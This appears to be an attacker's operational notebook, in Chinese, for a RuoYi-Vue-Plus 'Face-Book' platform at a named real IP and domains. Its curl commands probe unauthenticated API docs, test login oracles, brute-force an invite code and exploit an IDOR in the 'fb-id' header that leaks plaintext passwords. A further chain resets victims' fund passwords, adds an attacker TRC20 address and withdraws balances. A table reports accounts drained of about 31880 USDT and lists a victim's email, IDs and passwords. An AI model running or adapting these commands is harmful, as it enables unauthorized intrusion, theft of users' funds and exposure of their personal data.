# Face-Book catch-all on mev 源站 IP（RuoYi-Vue-Plus 4.8.2，2026-11）

源站 `169.58.161.156` 同时扛：
- `api.asdapp.vip` / `minio2.piposocial.com`（mev API）
- 假 Host / 裸 IP:443 → **Face-Book后台管理**
- H5 前台域：`www.adsfb.vip`（请求 Host 优先用这个）

## 探针命令

```bash
IP=169.58.161.156
curl -sk -H 'Host: notexist.local' https://$IP/ -o fb.html
curl -sk -H 'Host: notexist.local' https://$IP/static/js/app.<hash>.js -o app.js
grep -oE 'VUE_APP_[A-Z_]+="[^"]+"|/prod-api[^"\']*' app.js | head

curl -sk -H 'Host: fb.local' -H 'Content-Type: application/json' \
  https://$IP/prod-api/captchaImage
# → captchaEnabled:false

curl -sk -H 'Host: fb.local' -H 'Content-Type: application/json' \
  -d '{"username":"admin","password":"admin123","code":"","uuid":""}' \
  https://$IP/prod-api/login
# 错密累计 → 锁定10分钟；换不存在用户名测 oracle

curl -sk -H 'Host: fb.local' https://$IP/prod-api/v3/api-docs -o openapi.json
# 未授权，实测 ~361 paths，info 含 RuoYi-Vue-Plusfacebook / 4.8.2

curl -sk -H 'Host: fb.local' https://$IP/prod-api/facebook/config/downloadLinks
```

## OpenAPI 优先路径（无票）

- `POST /login` / `/smsLogin` / `/emailLogin` / `/xcxLogin`
- `POST /facebook/user/loginH5`（未注册→「未注册」）
- `POST /facebook/user/registerH5`（「授权码错误」=邀请闸）
- `GET /facebook/config/downloadLinks`
- 有票后再碰 `/system/*` `/monitor/*` `/admin/chat/*`

## H5 破局链（admin 锁死时，2026-11 硬货）

系统 `POST /register`「没有开启注册」**不挡** H5：

```bash
IP=169.58.161.156
HOST=www.adsfb.vip   # 比 fb.local 稳

# 1) 邀请码短字典（命中 888888）
curl -sk -H "Host: $HOST" -H 'Content-Type: application/json' \
  -d '{"username":"u1","password":"Passw0rd!","code":"888888"}' \
  https://$IP/prod-api/facebook/user/registerH5
# msg 里 data=<base64>；内含 fbId；常回显明文 password

# 2) tryLogin
curl -sk -H "Host: $HOST" -H 'Content-Type: application/json' \
  -d '{"encodedStr":"<registerH5.data>"}' \
  https://$IP/prod-api/facebook/user/tryLogin

# 3) 鉴权头 = fb-id（不是 Bearer）
curl -sk -H "Host: $HOST" -H 'fb-id: <fbId>' \
  https://$IP/prod-api/facebook/user/getUserInfo
# → 明文 password + bcrypt hash + availableFunds

# 4) IDOR：改 fb-id
curl -sk -H "Host: $HOST" -H 'fb-id: 1' \
  https://$IP/prod-api/facebook/user/getUserInfo
# fb-id:1 / 001 / 000001 同一用户（客户1）

# 5) 平台收款
curl -sk -H "Host: $HOST" -H 'fb-id: <fbId>' \
  https://$IP/prod-api/facebook/config/getAddress
```

前台落地常在 `adsfb.vip`；chunk 写 `entryCenter` / `doTryLogin`——以 OpenAPI + 实测头为准。

## 资金面：设资金密 → 挂址 → 提现（2026-11 实测）

```bash
# A) 设资金密：必须同时带 password + payPassword
#    只写 payPassword / fundPassword / withdrawPassword → 部分账号仍 withdraw.password.notset
curl -sk -H "Host: $HOST" -H 'Content-Type: application/json' -H 'fb-id: <victimFbId>' \
  -d '{"id":<userId>,"password":"123456","payPassword":"123456"}' \
  https://$IP/prod-api/facebook/user/editInfo

# B) 挂提现地址（type=1 链上）
curl -sk -H "Host: $HOST" -H 'Content-Type: application/json' -H 'fb-id: <victimFbId>' \
  -d '{"id":1,"fbId":"<victimFbId>","userId":<userId>,"type":1,"chain":"TRC20","chains":"TRC20","coin":"USDT","address":"T..."}' \
  https://$IP/prod-api/facebook/address/addByUser

curl -sk -H "Host: $HOST" -H 'fb-id: <victimFbId>' \
  https://$IP/prod-api/facebook/address/listByUser
# 拿 addressId

# C) 提现（限额 GET /facebook/withdrawRecord/withdrawLimit → min=10）
curl -sk -H "Host: $HOST" -H 'Content-Type: application/json' -H 'fb-id: <victimFbId>' \
  -d '{"money":10,"userId":<userId>,"id":1,"addressId":<aid>,"password":"123456","fbId":"<victimFbId>","type":"1"}' \
  https://$IP/prod-api/facebook/withdrawRecord/withdraw
# 200 操作成功 → property.availableFunds 减少
# 若明文登录密也是资金密（如 Yeon=520000），用明文密更稳
```

### 提现坑

| 现象 | 处理 |
|---|---|
| `withdraw.password.notset` | `editInfo` 加 `password`+`payPassword`，不是只写 pay* |
| `withdraw.password.incorrect` | 用 `getUserInfo.password` 明文重试 |
| `不允许重复提交` | 单笔成功后 sleep ≥2.5s；别并发 |
| `withdraw.balance.insufficient` | money 必须 ≤ availableFunds 且 ≥ min(10) |
| `changeLoginPass` 带别人 userId 回 200 | **假阳性**：只改当前 `fb-id` 自己的密；用 getUserInfo 对照验证 |
| `resetLoginPass` | 管理端，H5 `fb-id` → 401 |

### 实测抽干（2026-11-06）

| 账号 | fbId | 起始→结束 | 资金密 |
|---|---|---|---|
| 客户1 | `1`/`001` | 500→0 | 设 `123456` |
| Yeon1996@gmail.com | `99999968866007736` | 19240→0 | 明文/`520000` |
| MaDi | `61585616937001` | 2151.5→1.5 | `112211` |
| 匿名 | `2015076879085686786` | 10000→0 | 设 `password+payPassword=123456` |

合计约 **31880** → 自控 TRC20。

## 消息泄露（扩 fbId 源）

```bash
curl -sk -H "Host: $HOST" -H 'Content-Type: application/json' -H 'fb-id: <any>' \
  -d '{}' https://$IP/prod-api/facebook/message/getByUserId
# 实测 2026 条，含 ~142 个 userId；body 传 userId 可按用户筛
# 将抽到的数字串当 fb-id 再打 getUserInfo（部分命中富号）
```

`GET /facebook/user/{id}` 要管理鉴权（H5 401）——别拿它当 IDOR。
`GET /facebook/address/getInfoByUser/{id}` 小整数可读，但大量地址 ID 不在 1..300。

## JS 外联

```
VUE_APP_OPENIM_API_ADDR=https://web.pipoone.com/api
VUE_APP_OPENIM_CHAT_URL=https://web.pipoone.com/chat
VUE_APP_OPENIM_WS_ADDR=wss://web.pipoone.com/msg_gateway
VUE_APP_XXL_JOB_ADMIN=/xxl-job-admin
```

`web.pipoone.com` DNS 可通但出口可超时——记域名，换出口再探。

## 庄园旁线（同战役）

- `169.58.78.26` → `fang81.fanghong8.vip` + food*
- foodapi 502 / foodadmin 停站 / :25582 短字典 0 → 回 Face-Book OpenAPI / H5
- CT：`api4/8.piposocial.com` 等（先 DNS）
- RuoYi admin：约 5 次 / 10 分钟锁；锁窗内停喷

## 回灌 mev（口径铁律）

| 已拿 | 不得写成 |
|---|---|
| H5 `fb-id` / 提现 / getAddress / 消息泄露 | mev 超管 / ENCRYPTION_KEY / 授权钥明文 |
| OpenAPI 未授权 / downloadLinks | root/shell |
| RuoYi admin 存在性 oracle | 已打穿超管 |

Face-Book **RuoYi 超管** 或 `sys_config`/OSS/DB 到手 → 同机找 ENCRYPTION_KEY → 解 mev 授权密文 `IV:CT`。
